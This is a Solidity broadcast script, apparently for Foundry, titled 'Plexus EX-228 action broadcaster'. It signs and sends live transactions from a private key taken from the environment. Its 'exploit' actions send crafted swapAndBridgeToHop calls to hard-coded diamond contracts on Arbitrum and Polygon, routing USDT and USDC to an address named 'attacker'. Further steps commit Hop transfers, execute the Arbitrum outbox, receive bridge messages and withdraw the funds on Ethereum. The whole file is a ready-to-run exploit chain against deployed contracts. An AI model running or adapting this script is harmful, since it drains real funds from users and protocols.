// SPDX-License-Identifier: MIT
pragma solidity ^0.8.17;

interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function envOr(string calldata, address) external view returns (address);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}

/// @title Plexus EX-228 action broadcaster
/// @notice Reads PRIVATE_KEY and ACTION from env. Never prints keys.
///         ACTION values: exploit_arb, exploit_poly_usdt, exploit_poly_usdc,
///         commit_arb, commit_poly_usdt, commit_poly_usdc, outbox_arb,
///         receive_poly_usdt, receive_poly_usdc, withdraw_usdt, withdraw_usdc.
contract PlexusActions {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant NATIVE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    address constant ONEINCH = 0x1111111254EEB25477B68fb85Ed929f73A960582;
    address constant ARB_DIAMOND = 0x959AD92eaDD9e166FC98F504524458B9b68e9090;
    address constant POLY_DIAMOND = 0xE5F17F9dFb6d229619C9B36df5eFE38C439bA509;
    address constant ARB_USDT = 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9;
    address constant POLY_USDT = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
    address constant POLY_USDCE = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address constant ARB_HOP_BRIDGE = 0x72209Fe68386b37A40d6bCA04f78356fd342491f;
    address constant POLY_USDT_PROXY = 0x73C657d54E8512E59c691eA38a3Fa17a5e838c4c;
    address constant POLY_USDC_PROXY = 0xf8024972590cad31C47C41371ff5c98956311747;
    address constant ARB_OUTBOX = 0x0B9857ae2D4A3DBe74ffE1d7DF045bb7F96E4840;
    address constant POLY_USDT_WRAPPER = 0x1CD391bd1D915D189dE162F0F1963C07E60E4CD6;
    address constant POLY_USDC_WRAPPER = 0x1e1607db33D38715544E595A5D8f94557C487DfA;
    address constant L1_USDT_BRIDGE = 0x3E4a3a4796d16c0Cd582C382691998f7c06420B6;
    address constant L1_USDC_BRIDGE = 0x3666f603Cc164936C1b87e207F36BEBa4AC5f18a;

    struct SwapData { address swapRouter; address user; address srcToken; address dstToken; uint256 amount; bytes callData; }
    struct HopDescription { address srcToken; uint256 dstChainId; address recipient; uint256 bonderFee; uint256 amount; uint256 slippage; uint256 deadline; uint256 dstAmountOutMin; uint256 dstDeadline; address toDstToken; }

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory action = vm.envString("ACTION");
        vm.startBroadcast(pk);
        if (_eq(action, "exploit_arb")) {
            _hop(ARB_DIAMOND, ARB_USDT, attacker);
        } else if (_eq(action, "exploit_poly_usdt")) {
            _hop(POLY_DIAMOND, POLY_USDT, attacker);
        } else if (_eq(action, "exploit_poly_usdc")) {
            _hop(POLY_DIAMOND, POLY_USDCE, attacker);
        } else if (_eq(action, "commit_arb")) {
            (bool ok,) = ARB_HOP_BRIDGE.call(abi.encodeWithSignature("commitTransfers(uint256)", 1));
            require(ok, "commit_arb failed");
        } else if (_eq(action, "commit_poly_usdt")) {
            (bool ok,) = POLY_USDT_PROXY.call(abi.encodeWithSignature("commitTransfers(uint256)", 1));
            require(ok, "commit_poly_usdt failed");
        } else if (_eq(action, "commit_poly_usdc")) {
            (bool ok,) = POLY_USDC_PROXY.call(abi.encodeWithSignature("commitTransfers(uint256)", 1));
            require(ok, "commit_poly_usdc failed");
        } else if (_eq(action, "outbox_arb")) {
            _outbox();
        } else if (_eq(action, "receive_poly_usdt")) {
            _receive(POLY_USDT_WRAPPER);
        } else if (_eq(action, "receive_poly_usdc")) {
            _receive(POLY_USDC_WRAPPER);
        } else if (_eq(action, "withdraw_usdt")) {
            _withdraw(L1_USDT_BRIDGE);
        } else if (_eq(action, "withdraw_usdc")) {
            _withdraw(L1_USDC_BRIDGE);
        } else {
            revert("unknown ACTION");
        }
        vm.stopBroadcast();
    }

    function _hop(address diamond, address token, address attacker) internal {
        SwapData memory s = SwapData({swapRouter: ONEINCH, user: attacker, srcToken: NATIVE, dstToken: token, amount: 0, callData: abi.encodeWithSignature("owner()")});
        HopDescription memory hd = HopDescription({
            srcToken: token, dstChainId: 1, recipient: attacker, bonderFee: 5000, amount: 0,
            slippage: 0, deadline: block.timestamp + 3600, dstAmountOutMin: 0, dstDeadline: block.timestamp + 7200, toDstToken: token
        });
        (bool ok, bytes memory ret) = diamond.call(abi.encodeWithSignature(
            "swapAndBridgeToHop((address,address,address,address,uint256,bytes),(address,uint256,address,uint256,uint256,uint256,uint256,uint256,uint256,address))",
            s, hd
        ));
        require(ok, string(ret));
    }

    function _outbox() internal {
        bytes32[] memory proof = _parseProof(vm.envString("PROOF"));
        uint256 index = vm.envUint("PATH");
        address l2Sender = _parseAddress(vm.envString("L2_SENDER"));
        address to = _parseAddress(vm.envString("L1_DEST"));
        uint256 l2Block = vm.envUint("L2_BLOCK");
        uint256 l1Block = vm.envUint("L1_BLOCK");
        uint256 l2Timestamp = vm.envUint("L2_TIMESTAMP");
        uint256 value = vm.envUint("VALUE");
        bytes memory data = _parseBytes(vm.envString("CALLDATA"));
        (bool ok,) = ARB_OUTBOX.call(abi.encodeWithSignature(
            "executeTransaction(bytes32[],uint256,address,address,uint256,uint256,uint256,uint256,bytes)",
            proof, index, l2Sender, to, l2Block, l1Block, l2Timestamp, value, data
        ));
        require(ok, "outbox execute failed");
    }

    function _receive(address wrapper) internal {
        bytes memory payload = _parseBytes(vm.envString("PAYLOAD"));
        (bool ok,) = wrapper.call(abi.encodeWithSignature("receiveMessage(bytes)", payload));
        require(ok, "receiveMessage failed");
    }

    function _withdraw(address bridge) internal {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        address recipient = vm.envOr("RECIPIENT", attacker);
        bytes32 transferId = bytes32(_parseBytes32(vm.envString("TRANSFER_ID")));
        uint256 amount = vm.envUint("AMOUNT");
        bytes32 nonce = bytes32(_parseBytes32(vm.envString("TRANSFER_NONCE")));
        uint256 bonderFee = vm.envUint("BONDER_FEE");
        bytes32[] memory siblings = new bytes32[](0);
        (bool ok,) = bridge.call(abi.encodeWithSignature(
            "withdraw(address,uint256,bytes32,uint256,uint256,uint256,bytes32,uint256,uint256,bytes32[],uint256)",
            recipient, amount, nonce, bonderFee, 0, 0, transferId, amount, 0, siblings, 1
        ));
        require(ok, "withdraw failed");
    }

    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }

    function _parseProof(string memory csv) internal pure returns (bytes32[] memory) {
        bytes memory s = bytes(csv);
        uint256 count = 1;
        for (uint256 i; i < s.length; i++) if (s[i] == ",") count++;
        bytes32[] memory out = new bytes32[](count);
        uint256 idx;
        uint256 start;
        for (uint256 i; i <= s.length; i++) {
            if (i == s.length || s[i] == ",") {
                out[idx++] = bytes32(_parseBytes32(_slice(s, start, i)));
                start = i + 1;
            }
        }
        return out;
    }

    function _slice(bytes memory s, uint256 a, uint256 b) internal pure returns (string memory) {
        bytes memory t = new bytes(b - a);
        for (uint256 i = a; i < b; i++) t[i - a] = s[i];
        return string(t);
    }

    function _parseBytes32(string memory s) internal pure returns (uint256) {
        return _hexToUint(_parseBytes(s));
    }

    function _parseAddress(string memory s) internal pure returns (address) {
        return address(uint160(_parseBytes32(s)));
    }

    function _parseBytes(string memory s) internal pure returns (bytes memory) {
        bytes memory b = bytes(s);
        require(b.length >= 2 && b[0] == "0" && b[1] == "x", "hex 0x required");
        require((b.length - 2) % 2 == 0, "odd hex");
        bytes memory out = new bytes((b.length - 2) / 2);
        for (uint256 i = 2; i < b.length; i += 2) {
            out[(i - 2) / 2] = bytes1((_nibble(b[i]) << 4) | _nibble(b[i + 1]));
        }
        if (out.length == 0) return new bytes(0);
        return out;
    }

    function _hexToUint(bytes memory b) internal pure returns (uint256 v) {
        for (uint256 i; i < b.length; i++) v = (v << 8) | uint8(b[i]);
    }

    function _nibble(bytes1 c) internal pure returns (uint8) {
        uint8 x = uint8(c);
        if (x >= 48 && x <= 57) return x - 48;
        if (x >= 97 && x <= 102) return x - 87;
        if (x >= 65 && x <= 70) return x - 55;
        revert("bad hex");
    }
}
